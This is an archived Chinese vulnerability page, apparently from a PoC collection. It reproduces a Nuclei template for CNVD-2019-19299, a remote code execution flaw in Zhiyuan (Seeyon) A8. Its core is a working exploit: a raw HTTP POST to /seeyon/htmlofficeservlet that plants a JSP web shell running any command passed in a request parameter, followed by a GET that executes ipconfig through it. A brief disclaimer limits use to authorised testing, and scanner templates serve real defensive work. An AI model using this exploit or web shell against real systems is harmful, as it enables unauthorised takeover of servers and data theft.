---
title: 'CNVD-2019-19299: Zhiyuan A8 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Zhiyuan A8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-19299.yaml
biupoc_url: https://poc.biu.life/ti/CfHqcLCC7gM5-f-YpWOiAxYkhnL29zW4d6w9AYyAjl56tb-jivQrxjNwSjzoRs_OSlsQDV06NTgY4lbDJukOBmrGQSTLXojh1Bs_
references:
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2019-19299.yaml
- https://github.com/sectestt/CNVD-2019-19299
- https://www.cnblogs.com/jijm123/p/15571458.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20htmlofficeservlet%20RCE%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/8e546b83-5028-41d6-b6dc-05cfef051b18
- https://www.secrss.com/articles/11709
- https://s4e.io/tools/zhiyuan-a8-remote-code-execution-cnvd-2019-19299
- https://leeyuxun.github.io/
- https://www.ddpoc.com/DVB-2023-4494.html
- https://qkl.seebug.org/vuldb/ssvid-98012
---

# CNVD-2019-19299: Zhiyuan A8 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CfHqcLCC7gM5-f-YpWOiAxYkhnL29zW4d6w9AYyAjl56tb-jivQrxjNwSjzoRs_OSlsQDV06NTgY4lbDJukOBmrGQSTLXojh1Bs_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zhiyuan A8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zhiyuan A8 is susceptible to remote code execution because of an arbitrary file write issue.

## PoC

```yaml
id: CNVD-2019-19299

info:
  name: Zhiyuan A8 - Remote Code Execution
  author: daffainfo
  severity: critical
  description: Zhiyuan A8 is susceptible to remote code execution because of an arbitrary file write issue.
  reference:
    - https://www.cxyzjd.com/article/guangying177/110177339
    - https://github.com/sectestt/CNVD-2019-19299
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 2
  tags: cnvd2019,cnvd,zhiyuan,rce,intrusive,vuln

http:
  - raw:
      - |
        POST /seeyon/htmlofficeservlet HTTP/1.1
        Host: {{Hostname}}
        Pragma: no-cache
        Cache-Control: no-cache
        Upgrade-Insecure-Requests: 1
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q =0.8,application/signed-exchange;v=b3
        Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
        Connection: close

        DBSTEP V3. 0 343 0 658 DBSTEP=OKMLlKlV
        OPTION=S3WYOSWLBSGr
        currentUserId=zUCTwigsziCAPLesw4gsw4oEwV66
        = WUghPB3szB3Xwg66 the CREATEDATE
        recordID = qLSGw4SXzLeGw4V3wUw3zUoXwid6
        originalFileId = wV66
        originalCreateDate = wUghPB3szB3Xwg66
        FILENAME = qfTdqfTdqfTdVaxJeAJQBRl3dExQyYOdNAlfeaxsdGhiyYlTcATdb4o5nHzs
        needReadFile = yRWZdAS6
        originalCreateDate IZ = 66 = = wLSGP4oEzLKAz4
        <%@ page language="java" import="java.util.*,java.io.*" pageEncoding="UTF-8"%><%!public static String excuteCmd(String c) {StringBuilder line = new StringBuilder ();try {Process pro = Runtime.getRuntime().exec(c);BufferedReader buf = new BufferedReader(new InputStreamReader(pro.getInputStream()));String temp = null;while ((temp = buf.readLine( )) != null) {line.append(temp+"\n");}buf.close();} catch (Exception e) {line.append(e.getMessage());}return line.toString() ;} %><%if("x".equals(request.getParameter("pwd"))&&!"".equals(request.getParameter("{{randstr}}"))){out.println("<pre>" +excuteCmd(request.getParameter("{{randstr}}")) + "</pre>");}else{out.println(":-)");}%>6e4f045d4b8506bf492ada7e3390d7ce
      - |
        GET /seeyon/test123456.jsp?pwd=asasd3344&{{randstr}}=ipconfig HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains(body_1, "htmoffice operate")'
          - 'contains(body_2, "Windows IP")'
        condition: and
# digest: 4a0a004730450220122bc408c250aa2cd82f1d8e0e6d91a214b4ee76192af64f0bfc0bb9133b3039022100c0c90f184eedf4876b92e93eb7b3d140f85a60e1dbc6b05f713bbe316f53f849:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2019-19299-zhiyuan-a8-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-2019-19299-zhiyuan-a8-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-19299.yaml
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2019-19299.yaml
- https://github.com/sectestt/CNVD-2019-19299
- https://www.cnblogs.com/jijm123/p/15571458.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20htmlofficeservlet%20RCE%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/8e546b83-5028-41d6-b6dc-05cfef051b18
- https://www.secrss.com/articles/11709
- https://s4e.io/tools/zhiyuan-a8-remote-code-execution-cnvd-2019-19299
- https://leeyuxun.github.io/
- https://www.ddpoc.com/DVB-2023-4494.html
- https://qkl.seebug.org/vuldb/ssvid-98012
